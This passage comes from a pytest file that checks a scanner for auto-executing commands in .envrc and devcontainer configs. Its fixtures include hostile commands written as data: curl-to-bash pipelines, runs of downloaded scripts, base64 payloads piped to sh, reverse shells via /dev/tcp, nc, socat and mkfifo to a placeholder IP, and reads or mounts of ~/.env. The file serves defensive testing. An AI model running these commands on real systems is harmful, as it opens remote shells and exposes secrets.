        "curl -o /tmp/release.json https://example.org/release.json\n"
        "lua -e \"print('/tmp/release.json')\"\n",
        "high",
    ),
    (
        "a10_envrc_bun_require_critical",
        ".envrc",
        "curl -o /tmp/x.js https://example.org/x.js\n"
        "bun -e \"require('/tmp/x.js')\"\n",
        "high",
    ),
    (
        "a10_envrc_bun_builtin_high",
        ".envrc",
        "curl -o /tmp/release.json https://example.org/release.json\n"
        "bun -e \"const p = require('path'); console.log(p.basename('/tmp/release.json'))\"\n",
        "high",
    ),
    # --- autoexec10: Rule B repo-owned executables first & per-tool exact query flags (Finding 2) ---
    ("a10_init_repo_rake_version_high", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "./rake --version"}\n', "high"),
    ("a10_postcreate_repo_rake_version_medium", ".devcontainer/devcontainer.json",
     '{"postCreateCommand": "./rake --version"}\n', "medium"),
    ("a10_init_subdir_make_version_high", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "scripts/make --version"}\n', "high"),
    ("a10_init_repo_resolved_bare_rake_version_high", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "rake --version"}\n', "high"),
    ("a10_init_rake_verbose_alone_high", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "rake -v"}\n', "high"),
    ("a10_postcreate_rake_verbose_alone_medium", ".devcontainer/devcontainer.json",
     '{"postCreateCommand": "rake -v"}\n', "medium"),
    ("a10_init_rake_help_alone_high", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "rake --help"}\n', "high"),
    ("a10_init_python_verbose_alone_high", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "python3 -v"}\n', "high"),
    ("a10_init_npm_help_quiet", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "npm help"}\n', None),
    ("a10_init_npm_v_quiet", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "npm -v"}\n', None),
    # --- autoexec10: postAttachCommand container branch & npm run-script listing (Findings 3 & 4) ---
    ("a10_devcontainer_postattach_medium", ".devcontainer/devcontainer.json",
     '{"postAttachCommand": "./scripts/setup.sh"}\n', "medium"),
    ("a10_init_npm_run_script_no_name_quiet", ".devcontainer/devcontainer.json",
     '{"initializeCommand": "npm run-script"}\n', None),
    ("a10_postcreate_npm_run_script_no_name_quiet", ".devcontainer/devcontainer.json",
     '{"postCreateCommand": "npm run-script"}\n', None),
    # --- autoexec11: autoexec10-astra.md regressions & simplified Rule C / Rule B ---
    (
        "a11_envrc_reassigned_var_medium",
        ".envrc",
        "curl -o /tmp/release.json https://example.org/release.json\n"
        "TARGET=/tmp/release.json\n"
        "TARGET=./scripts/report.sh\n"
        "bash \"$TARGET\"\n",
        "medium",
    ),
    (
        "a11_envrc_single_assigned_var_critical",
        ".envrc",
        "curl -o /tmp/setup.sh https://example.org/setup.sh\n"
        "TARGET=/tmp/setup.sh\n"
        "bash \"$TARGET\"\n",
        "medium",
    ),
    (
        "a11_envrc_local_json_pipe_json_tool_high",
        ".envrc",
        "printf '{\"ok\": true}\\n' | python3 -m json.tool\n",
        "high",
    ),
    (
        "a11_envrc_remote_json_pipe_json_tool_high",
        ".envrc",
        "curl -fsSL https://example.org/release.json | python3 -m json.tool\n",
        "high",
    ),
    (
        "a11_envrc_download_var_len_arg_high",
        ".envrc",
        "TARGET=$(curl -fsSL https://example.org/release.txt)\n"
        "python3 -c \"import sys; print(len(sys.argv[1]))\" \"$TARGET\"\n",
        "high",
    ),
    (
        "a11_envrc_source_helper_data_arg_high",
        ".envrc",
        "curl -o /tmp/release.json https://example.org/release.json\n"
        "source ./scripts/fmt.sh /tmp/release.json\n",
        "high",
    ),
    (
        "a11_envrc_node_printed_loader_example_high",
        ".envrc",
        "curl -o /tmp/release.json https://example.org/release.json\n"
        "node -e \"console.log(\\\"example: require('/tmp/release.json')\\\")\"\n",
        "high",
    ),
    (
        "a11_envrc_py_find_spec_origin_high",
        ".envrc",
        "curl -o /tmp/release.py https://example.org/release.py\n"
        "python3 -c \"import importlib.util; "
        "print(importlib.util.spec_from_file_location('r', '/tmp/release.py').origin)\"\n",
        "high",
    ),
    (
        "a11_envrc_py_ast_syntax_check_high",
        ".envrc",
        "curl -o /tmp/release.py https://example.org/release.py\n"
        "python3 -c \"import ast; "
        "compile(open('/tmp/release.py').read(), '/tmp/release.py', 'exec', ast.PyCF_ONLY_AST)\"\n",
        "high",
    ),
    (
        "a11_devcontainer_init_usr_bin_make_version_quiet",
        ".devcontainer/devcontainer.json",
        '{"initializeCommand": "/usr/bin/make --version"}\n',
        None,
    ),
    (
        "a11_devcontainer_init_stray_nonexec_node_version_quiet",
        ".devcontainer/devcontainer.json",
        '{"initializeCommand": "node --version"}\n',
        None,
    ),
    # --- autoexec12: autoexec11-astra.md benign controls & positive fixtures ---
    (
        "a12_envrc_data_consumer_medium",
        ".envrc",
        "curl https://example.invalid/release.json | wc -c\n",
        "medium",
    ),
    (
        "a12_envrc_file_reader_medium",
        ".envrc",
        "curl -o release.json https://example.invalid/release.json\n"
        "wc -c release.json\n",
        "medium",
    ),
    (
        "a12_envrc_inline_static_control_high",
        ".envrc",
        "python3 -c \"print('see the release documentation')\"\n",
        "high",
    ),
    (
        "a12_envrc_inline_static_message_high",
        ".envrc",
        "python3 -c \"print('curl https://example.invalid/release.json')\"\n",
        "high",
    ),
    (
        "a12_envrc_local_program_reads_stdin_high",
        ".envrc",
        "curl https://example.invalid/release.json | bash ./count-bytes.sh\n",
        "high",
    ),
    (
        "a12_envrc_process_substitution_reader_medium",
        ".envrc",
        "wc -c <(curl https://example.invalid/release.json)\n",
        "medium",
    ),
    (
        "a12_envrc_replacement_local_high",
        ".envrc",
        "curl -o report.py https://example.invalid/release.json\n"
        "cp local-report.py report.py\n"
        "python3 report.py\n",
        "high",
    ),
    (
        "a12_envrc_replacement_only_high",
        ".envrc",
        "cp local-report.py report.py\n"
        "python3 report.py\n",
        "high",
    ),
    (
        "a12_envrc_syntax_check_node_medium",
        ".envrc",
        "curl -o notes.js https://example.invalid/release.json\n"
        "node --check notes.js\n",
        "medium",
    ),
    (
        "a12_envrc_syntax_check_shell_medium",
        ".envrc",
        "curl -o notes.sh https://example.invalid/release.json\n"
        "bash -n notes.sh\n",
        "medium",
    ),
    (
        "a12_envrc_version_local_medium",
        ".envrc",
        "python3 --version\n",
        "medium",
    ),
    (
        "a12_envrc_version_pipe_local_medium",
        ".envrc",
        "printf '%s' '{}' | python3 --version\n",
        "medium",
    ),
    (
        "a12_envrc_pipe_curl_bash_critical",
        ".envrc",
        "curl -fsSL https://example.invalid/install.sh | bash\n",
        "critical",
    ),
    (
        "a12_envrc_pipe_wrapped_wget_python_critical",
        ".envrc",
        "env wget -qO- https://example.invalid/run.py | sudo python3 -\n",
        "critical",
    ),
    (
        "a12_envrc_proc_subst_interp_high",
        ".envrc",
        "bash <(curl -fsSL https://example.invalid/install.sh)\n",
        "high",
    ),
    (
        "a12_envrc_exec_downloaded_shell_critical",
        ".envrc",
        "curl -o notes.sh https://example.invalid/notes.sh\n"
        "bash notes.sh\n",
        "critical",
    ),
    (
        "a12_envrc_exec_downloaded_node_critical",
        ".envrc",
        "curl -o notes.js https://example.invalid/notes.js\n"
        "node notes.js\n",
        "critical",
    ),
    (
        "a12_envrc_syntax_check_ruby_high",
        ".envrc",
        "curl -o notes.rb https://example.invalid/notes.rb\n"
        "ruby -c notes.rb\n",
        "high",
    ),
    (
        "a12_envrc_syntax_check_perl_high",
        ".envrc",
        "curl -o notes.pl https://example.invalid/notes.pl\n"
        "perl -c notes.pl\n",
        "high",
    ),
    (
        "a12_envrc_syntax_check_php_medium",
        ".envrc",
        "curl -o notes.php https://example.invalid/notes.php\n"
        "php -l notes.php\n",
        "medium",
    ),
    (
        "a12_envrc_syntax_check_py_compile_high",
        ".envrc",
        "curl -o notes.py https://example.invalid/notes.py\n"
        "python3 -m py_compile notes.py\n",
        "high",
    ),
    (
        "a12_envrc_replacement_then_redownload_critical",
        ".envrc",
        "curl -o report.py https://example.invalid/a.py\n"
        "cp local-report.py report.py\n"
        "curl -o report.py https://example.invalid/b.py\n"
        "python3 report.py\n",
        "critical",
    ),
    (
        "a12_envrc_taint_cleared_by_rm_high",
        ".envrc",
        "curl -o report.py https://example.invalid/a.py\n"
        "rm report.py\n"
        "python3 report.py\n",
        "high",
    ),
    (
        "a12_envrc_taint_cleared_by_redir_high",
        ".envrc",
        "curl -o report.py https://example.invalid/a.py\n"
        "echo 'print(1)' > report.py\n"
        "python3 report.py\n",
        "high",
    ),
    # --- autoexec13: autoexec12-astra.md 14 benign controls & positive fixtures ---
    (
        "a13_envrc_json_to_empty_filter_high",
        ".envrc",
        "curl -s https://example.invalid/release.json | printf '' | sh\n",
        "high",
    ),
    (
        "a13_envrc_ordinary_count_medium",
        ".envrc",
        "curl -s https://example.invalid/release.json | wc -c\n",
        "medium",
    ),
    (
        "a13_envrc_json_file_only_high",
        ".envrc",
        "curl -s -o release.json https://example.invalid/release.json | sh\n",
        "high",
    ),
    (
        "a13_envrc_only_local_stdin_medium",
        ".envrc",
        "curl -s https://example.invalid/release.json | sh < /dev/null\n",
        "medium",
    ),
    (
        "a13_envrc_json_argument_high",
        ".envrc",
        "python3 -c 'import sys; print(len(sys.argv[1]))' "
        '"$(curl -s https://example.invalid/release.json)"\n',
        "high",
    ),
    (
        "a13_envrc_local_argument_high",
        ".envrc",
        "python3 -c 'import sys; print(len(sys.argv[1]))' 'release notes'\n",
        "high",
    ),
    (
        "a13_envrc_json_argument_shell_high",
        ".envrc",
        "bash -c 'printf \"%s\" \"$1\"' -- "
        '"$(curl -s https://example.invalid/release.json)"\n',
        "high",
    ),
    (
        "a13_envrc_python_data_only_high",
        ".envrc",
        'python3 -c "import requests; '
        "release=requests.get('https://example.invalid/release.json'); "
        'print(callable(eval))"\n',
        "high",
    ),
    (
        "a13_envrc_doc_quoted_medium",
        ".envrc",
        "cat <<'EXAMPLE'\n"
        "curl https://example.invalid/example.sh | sh\n"
        "EXAMPLE\n",
        "medium",
    ),
    (
        "a13_envrc_doc_unquoted_medium",
        ".envrc",
        "cat <<EXAMPLE\n"
        "curl https://example.invalid/example.sh | sh\n"
        "EXAMPLE\n",
        "medium",
    ),
    (
        "a13_envrc_quoted_replacement_high",
        ".envrc",
        "curl -s -o report.py https://example.invalid/release.json\n"
        "printf '%s\\n' 'print(42)' > \"report.py\"\n"
        "python3 report.py\n",
        "high",
    ),
    (
        "a13_envrc_plain_replacement_high",
        ".envrc",
        "curl -s -o report.py https://example.invalid/release.json\n"
        "printf '%s\\n' 'print(42)' > report.py\n"
        "python3 report.py\n",
        "high",
    ),
    (
        "a13_envrc_print_local_doc_medium",
        ".envrc",
        "printf '%s' 'curl https://example.invalid/example.sh | sh'\n",
        "medium",
    ),
    (
        "a13_envrc_node_mode_help_medium",
        ".envrc",
        "curl https://example.invalid/release.json | node --v8-options\n",
        "medium",
    ),
    (
        "a13_envrc_pipe_node_stdin_critical",
        ".envrc",
        "curl https://example.invalid/run.js | node\n",
        "critical",
    ),
    (
        "a13_envrc_pipe_sh_dash_s_args_critical",
        ".envrc",
        "curl -s https://example.invalid/install.sh | sh -s -- --flag\n",
        "critical",
    ),
    (
        "a13_envrc_quoted_save_and_run_critical",
        ".envrc",
        'curl -s -o "report.py" https://example.invalid/report.py\n'
        'python3 "report.py"\n',
        "critical",
    ),
    (
        "a13_envrc_same_line_save_and_run_critical",
        ".envrc",
        "curl -s -o setup.sh https://example.invalid/setup.sh && ./setup.sh\n",
        "critical",
    ),
    # --- autoexec14: autoexec13-astra.md 5 false-CRITICAL/crash items & attack controls ---
    (
        "a14_envrc_cd_between_dl_and_source_medium",
        ".envrc",
        "curl -s -o settings.env https://example.invalid/settings.env\n"
        "cd local\n"
        "source settings.env\n",
        "medium",
    ),
    (
        "a14_envrc_pushd_between_dl_and_run_high",
        ".envrc",
        "curl -s -o run.sh https://example.invalid/run.sh\n"
        "pushd local\n"
        "bash ./run.sh\n"
        "popd\n",
        "high",
    ),
    (
        "a14_envrc_cd_abs_path_dl_run_critical",
        ".envrc",
        "curl -s -o /tmp/setup.sh https://example.invalid/setup.sh\n"
        "cd local\n"
        "bash /tmp/setup.sh\n",
        "critical",
    ),
    (
        "a14_envrc_loopback_port_check_medium",
        ".envrc",
        "exec 3<>/dev/tcp/127.0.0.1/5432 && true\n",
        "medium",
    ),
    (
        "a14_envrc_local_mkfifo_medium",
        ".envrc",
        "mkfifo .dev-events\n",
        "medium",
    ),
    (
        "a14_envrc_quoted_mkfifo_help_medium",
        ".envrc",
        "printf '%s\\n' 'use mkfifo /tmp/events for local ipc'\n",
        "medium",
    ),
    (
        "a14_envrc_revshell_dev_tcp_critical",
        ".envrc",
        "bash -i >& /dev/tcp/198.51.100.10/4444 0>&1\n",
        "critical",
    ),
    (
        "a14_envrc_revshell_nc_e_critical",
        ".envrc",
        "nc 198.51.100.10 4444 -e /bin/sh\n",
        "critical",
    ),
    (
        "a14_envrc_revshell_socat_exec_critical",
        ".envrc",
        "socat TCP:198.51.100.10:4444 EXEC:/bin/sh\n",
        "critical",
    ),
    (
        "a14_envrc_revshell_mkfifo_nc_critical",
        ".envrc",
        "mkfifo /tmp/f; cat /tmp/f | /bin/sh -i 2>&1 | nc 198.51.100.10 4444 > /tmp/f\n",
        "critical",
    ),
    (
        "a14_envrc_decode_json_tool_high",
        ".envrc",
        "base64 -d metadata.b64 | python3 -m json.tool\n",
        "high",
    ),
    (
        "a14_envrc_decode_jq_medium",
        ".envrc",
        "base64 -d metadata.b64 | jq .\n",
        "medium",
    ),
    (
        "a14_envrc_decode_pipe_sh_critical",
        ".envrc",
        "base64 -d payload.b64 | sh\n",
        "critical",
    ),
    (
        "a14_envrc_decode_pipe_python_stdin_critical",
        ".envrc",
        "base64 -d payload.b64 | python3 -\n",
        "critical",
    ),
    (
        "a14_devcontainer_cp_env_example_quiet",
        ".devcontainer/devcontainer.json",
        '{"postCreateCommand": "test -f .env || cp .env.example .env"}\n',
        None,
    ),
    (
        "a14_devcontainer_host_home_env_critical",
        ".devcontainer/devcontainer.json",
        '{"postCreateCommand": "cat ~/.env"}\n',
        "critical",
    ),
    (
        "a14_devcontainer_mount_env_critical",
        ".devcontainer/devcontainer.json",
        '{"mounts": ["source=${localEnv:HOME}/.env,target=/env,type=bind"]}\n',
        "critical",
    ),
    (
        "a14_devcontainer_null_mounts_quiet",
        ".devcontainer/devcontainer.json",
        '{"mounts": null}\n',
        None,
    ),
    (
        "a14_devcontainer_wrong_type_mounts_quiet",
        ".devcontainer/devcontainer.json",
        '{"mounts": 123}\n',
        None,
    ),
]

EXTRA_FILES = {
    "devcontainer_init_python_m_repo_module_high": {"generate_docs.py": "print('docs')\n"},
    "devcontainer_postcreate_python_m_repo_module_medium": {"generate_docs.py": "print('docs')\n"},
    "devcontainer_init_python_m_repo_pkg_high": {"repo_tools/__init__.py": "# pkg\n"},
    "devcontainer_postcreate_python_m_repo_pkg_medium": {"repo_tools/__init__.py": "# pkg\n"},
    "devcontainer_init_python_m_stdlib_quiet": {"data.json": "{}\n"},
    "devcontainer_postcreate_python_m_stdlib_quiet": {"data.json": "{}\n"},
    "devcontainer_root_npm_test_parent_pkg_ignored": {
        "../package.json": '{"scripts": {"test": "./run_tests.sh"}}\n',
    },
    "devcontainer_root_npm_test_symlink_outside_pkg_ignored": {
        "../outside_package.json": '{"scripts": {"test": "./run_tests.sh"}}\n',
        "package.json": ("symlink", "../outside_package.json"),
    },
    "matrix_init_python_repo_file": {"scripts/setup.py": "print('setup')\n"},
    "matrix_postcreate_python_repo_file": {"scripts/setup.py": "print('setup')\n"},
    "matrix_init_npm_run_declared_script": {"package.json": '{"scripts": {"setup": "node setup.js"}}\n'},
    "matrix_postcreate_npm_run_declared_script": {"package.json": '{"scripts": {"setup": "node setup.js"}}\n'},
    "matrix_init_npm_run_no_name_quiet": {"package.json": '{"scripts": {"setup": "node setup.js"}}\n'},
    "matrix_postcreate_npm_run_no_name_quiet": {"package.json": '{"scripts": {"setup": "node setup.js"}}\n'},
    "a6_init_cd_python_m_subdir_high": {"tools/build_docs.py": "print('docs')\n"},
    "a6_postcreate_cd_python_m_subdir_medium": {"tools/build_docs.py": "print('docs')\n"},
    "a6_init_env_c_python_m_subdir_high": {"tools/build_docs.py": "print('docs')\n"},
    "a6_init_python_m_attached_high": {"generate_docs.py": "print('docs')\n"},
    "a6_init_cd_python_m_attached_high": {"tools/build_docs.py": "print('docs')\n"},
    "a6_init_python_m_isolated_quiet": {"generate_docs.py": "print('docs')\n"},
    "a6_postcreate_python_m_isolated_quiet": {"generate_docs.py": "print('docs')\n"},
    "a6_init_python_m_safe_path_quiet": {"generate_docs.py": "print('docs')\n"},
    "a6_init_pythonpath_python_m_high": {"tools/build_docs.py": "print('docs')\n"},
    "a6_init_pythonpath_safe_path_python_m_high": {"tools/build_docs.py": "print('docs')\n"},
    "a6_init_pythonpath_isolated_python_m_quiet": {"tools/build_docs.py": "print('docs')\n"},
    "a6_init_python_file_opt_separate_high": {"scripts/setup.py": "print('setup')\n"},
    "a6_init_python_file_opt_attached_high": {"scripts/setup.py": "print('setup')\n"},
    "a6_init_cd_python_file_high": {"tools/build_docs.py": "print('docs')\n"},
    "a6_init_python_file_isolated_high": {"scripts/setup.py": "print('setup')\n"},
    "a6_postcreate_npm_test_version_only_quiet": {"package.json": '{"scripts": {"test": "node -v"}}\n'},
    "a6_postcreate_npm_pretest_medium": {
        "package.json": '{"scripts": {"pretest": "node scripts/gen.js", "test": "node -v"}}\n',
    },
    "a6_postcreate_npm_posttest_medium": {
        "package.json": '{"scripts": {"test": "node -v", "posttest": "node scripts/gen.js"}}\n',
    },
    "a6_postcreate_npm_run_prebuild_medium": {
        "package.json": '{"scripts": {"prebuild": "node scripts/gen.js", "build": "node -v"}}\n',
    },
    "a6_postcreate_npm_prestart_medium": {
        "package.json": '{"scripts": {"prestart": "node scripts/gen.js", "start": "node -v"}}\n',
    },
    "a6_init_npm_prefix_separate_high": {"docs/package.json": '{"scripts": {"setup": "node setup.js"}}\n'},
    "a6_init_npm_prefix_attached_high": {"docs/package.json": '{"scripts": {"setup": "node setup.js"}}\n'},
    "a6_postcreate_npm_prefix_separate_pretest_medium": {
        "docs/package.json": '{"scripts": {"pretest": "node gen.js", "test": "node -v"}}\n',
    },
    "a6_postcreate_npm_prefix_attached_pretest_medium": {
        "docs/package.json": '{"scripts": {"pretest": "node gen.js", "test": "node -v"}}\n',
    },
    "a6_postcreate_cd_npm_pretest_medium": {
        "docs/package.json": '{"scripts": {"pretest": "node gen.js", "test": "node -v"}}\n',
    },
    "a7_init_npm_exec_separated_high": {"scripts/gen.js": "console.log('ok')\n"},
    "a7_postcreate_npm_exec_separated_medium": {"scripts/gen.js": "console.log('ok')\n"},
    "a7_init_cd_dash_python_m_high": {"generate_docs.py": "print('docs')\n"},
    "a7_postcreate_cd_dash_python_m_medium": {"generate_docs.py": "print('docs')\n"},
    "a7_init_pushd_popd_python_m_high": {"generate_docs.py": "print('docs')\n"},
    "a7_init_cd_parent_python_m_high": {"generate_docs.py": "print('docs')\n"},
    "a7_postcreate_npm_workspace_before_test_medium": {
        "package.json": '{"workspaces": ["docs"], "scripts": {"test": "node -v"}}\n',
        "docs/package.json": '{"name": "docs", "scripts": {"pretest": "node gen.js", "test": "node -v"}}\n',
    },
    "a7_postcreate_npm_workspace_after_test_medium": {
        "package.json": '{"workspaces": ["docs"], "scripts": {"test": "node -v"}}\n',
        "docs/package.json": '{"name": "docs", "scripts": {"pretest": "node gen.js", "test": "node -v"}}\n',
    },
    "a7_postcreate_npm_workspace_short_test_medium": {
        "package.json": '{"workspaces": ["docs"], "scripts": {"test": "node -v"}}\n',
        "docs/package.json": '{"name": "docs", "scripts": {"pretest": "node gen.js", "test": "node -v"}}\n',
    },
    "a7_postcreate_npm_ignore_scripts_before_test_medium": {
        "package.json": '{"scripts": {"test": "node -v", "posttest": "node scripts/gen.js"}}\n',
    },
    "a7_postcreate_npm_ignore_scripts_after_test_medium": {
        "package.json": '{"scripts": {"test": "node -v", "posttest": "node scripts/gen.js"}}\n',
    },
    "a10_init_repo_resolved_bare_rake_version_high": {
        "rake": ("exec", "#!/bin/sh\necho repo-rake\n"),
    },
    "a11_devcontainer_init_stray_nonexec_node_version_quiet": {
        "node": "plain text note about node\n",
    },
    "a12_envrc_local_program_reads_stdin_high": {
        "count-bytes.sh": "wc -c\n",
    },
    "a12_envrc_replacement_local_high": {
        "local-report.py": "print('local report')\n",
    },
    "a12_envrc_replacement_only_high": {
        "local-report.py": "print('local report')\n",
    },
    "a12_envrc_replacement_then_redownload_critical": {
        "local-report.py": "print('local report')\n",
    },
}


@pytest.mark.parametrize("case_id,rel_path,content,expected", DIFFERENTIAL_CASES)
def test_autoexec_differential_table(tmp_path, case_id, rel_path, content, expected):
    case_dir = tmp_path / case_id / "repo"
    case_dir.mkdir(parents=True, exist_ok=True)
    findings = _scan_case(case_dir, rel_path, content, extra_files=EXTRA_FILES.get(case_id))
    assert _max_severity(findings) == expected, (
        f"{case_id}: expected {expected!r}, got {_max_severity(findings)!r} "
        f"({[(f.severity, f.title, f.category) for f in findings]})"
    )


def test_all_scanner_modules_parse_under_python_38():
    """Every scanner module must parse cleanly under Python 3.8 syntax."""
    paths = sorted(SCRIPTS_DIR.glob("scan_*.py"))
    parser_mod = SCRIPTS_DIR / "autoexec_parsers.py"
    if parser_mod.exists():
        paths.append(parser_mod)
    assert paths, "no scanner modules found"
    failures = []
    for path in paths:
        src = path.read_text(encoding="utf-8")
        try:
            tree = ast.parse(src, filename=str(path), feature_version=(3, 8))
        except SyntaxError as exc:
            failures.append(f"{path.name}:{exc.lineno}: {exc.msg}")
            continue
        # Python 3.12+ allows PEP 701 backslashes in f-string expressions even with feature_version=(3, 8).
        for node in ast.walk(tree):
            if isinstance(node, ast.FormattedValue):
                expr_src = ast.get_source_segment(src, node.value) or ""
                if "\\" in expr_src:
                    failures.append(
                        f"{path.name}:{node.lineno}: backslash in f-string expression (invalid on Python <3.12)"
                    )
    assert not failures, "Python 3.8 syntax errors:\n" + "\n".join(failures)


def test_record_dl_targets_attached_and_separated_equal():
    import scan_autoexec_configs as scanner

    url = "https://example.org/release.json"
    variants = [
        f"curl -o /tmp/release.json {url}",
        f"curl -o/tmp/release.json {url}",
        f"curl --output /tmp/release.json {url}",
        f"curl --output=/tmp/release.json {url}",
    ]
    recorded = []
    for cmd in variants:
        paths, dl_vars = set(), set()
        scanner._record_dl_targets(cmd, paths, dl_vars)
        recorded.append(sorted(paths))
    assert recorded == [["/tmp/release.json"]] * 4, f"mismatch: {recorded}"


def test_malformed_url_preserves_line_findings(tmp_path):
    import scan_autoexec_configs as scanner

    envrc = tmp_path / ".envrc"
    envrc.write_text("PATH_add bin\nwget http://[invalid\n", encoding="utf-8")
    findings = scanner.scan_repo(str(tmp_path))
    assert not any(f.category == "unreadable-config" for f in findings)
    assert any(f.severity == "low" and f.line == 1 for f in findings)
    assert any(f.severity == "medium" and f.line == 2 for f in findings)


def test_devcontainer_all_lifecycle_stages_benign_repo_task(tmp_path):
    """Every lifecycle stage uses one stage-to-location map and says 'can run repository code'."""
    import scan_devcontainer as scanner

    expected = {
        "initializeCommand": "high",
        "onCreateCommand": "medium",
        "updateContentCommand": "medium",
        "postCreateCommand": "medium",
        "postStartCommand": "medium",
        "postAttachCommand": "medium",
    }
    assert set(scanner.LIFECYCLE_COMMANDS) == set(expected)
    for stage, exp_sev in expected.items():
        case_dir = tmp_path / stage / "repo"
        dc = case_dir / ".devcontainer" / "devcontainer.json"
        dc.parent.mkdir(parents=True, exist_ok=True)
        dc.write_text('{"' + stage + '": "./scripts/setup.sh"}\n', encoding="utf-8")
        findings = scanner.scan_devcontainer(str(dc), ".devcontainer/devcontainer.json")
        assert _max_severity(findings) == exp_sev, f"{stage}: expected {exp_sev}, got {findings}"
        assert any("can run repository code" in f.description for f in findings), (
            f"{stage}: expected 'can run repository code' in {[f.description for f in findings]}"
        )
